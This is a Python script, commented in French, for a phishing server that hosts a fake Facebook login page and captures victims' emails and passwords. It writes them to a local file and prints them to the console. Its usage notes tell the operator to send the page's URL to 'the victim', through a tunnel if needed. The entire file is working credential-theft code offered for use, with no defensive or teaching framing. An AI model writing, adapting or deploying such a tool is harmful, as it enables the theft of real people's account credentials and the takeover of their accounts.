"""
🎣 Phisher Facebook — Serveur local qui héberge la fausse page
et capture les identifiants de la victime.

Usage:
    python phisher.py
    → Ouvre http://localhost:8000 dans ton navigateur pour tester
    → Envoie l'URL à la victime (via tunnel si besoin)

Les identifiants capturés sont enregistrés dans :
    captures/captured_credentials.txt
"""

import json
import os
import time
from http.server import HTTPServer, SimpleHTTPRequestHandler
from urllib.parse import parse_qs

PORT = 8000
CAPTURE_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "captures")
CAPTURE_FILE = os.path.join(CAPTURE_DIR, "captured_credentials.txt")


class PhishHandler(SimpleHTTPRequestHandler):
    def _send_html(self):
        html_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "index.html")
        with open(html_path, "rb") as f:
            data = f.read()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        if self.path in ("/", "/index.html"):
            self._send_html()
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        if self.path != "/login":
            self.send_response(404)
            self.end_headers()
            return

        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length).decode("utf-8", errors="replace")

        # Deux formats possibles : JSON (fetch) ou form-data (fallback)
        email = password = ""
        try:
            if raw.startswith("{"):
                payload = json.loads(raw)
                email = payload.get("email", "")
                password = payload.get("password", "")
            else:
                parsed = parse_qs(raw)
                email = parsed.get("email", [""])[0]
                password = parsed.get("password", [""])[0]
        except Exception as e:
            print(f"[!] Erreur de parsing : {e}")

        now = time.strftime("%Y-%m-%d %H:%M:%S")
        line = f"[{now}] EMAIL: {email} | PASSWORD: {password}\n"

        os.makedirs(CAPTURE_DIR, exist_ok=True)
        with open(CAPTURE_FILE, "a", encoding="utf-8") as f:
            f.write(line)

        print("\n" + "=" * 60)
        print("  🎯 IDENTIFIANTS CAPTURÉS !")
        print(f"  Email    : {email}")
        print(f"  Mot de passe : {password}")
        print(f"  Enregistré dans : {CAPTURE_FILE}")
        print("=" * 60 + "\n")

        # Réponse JSON pour le fetch JS
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(b'{"ok": true}')

    def log_message(self, fmt, *args):
        # On garde la console lisible
        pass


def main():
    os.chdir(os.path.dirname(os.path.abspath(__file__)))
    server = HTTPServer(("0.0.0.0", PORT), PhishHandler)
    print(f"\n🎣 Serveur phishing démarré sur http://localhost:{PORT}")
    print(f"📁 Les captures seront enregistrées dans : {CAPTURE_FILE}")
    print("Appuie sur Ctrl+C pour arrêter.\n")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nArrêt du serveur.")
        server.server_close()


if __name__ == "__main__":
    main()
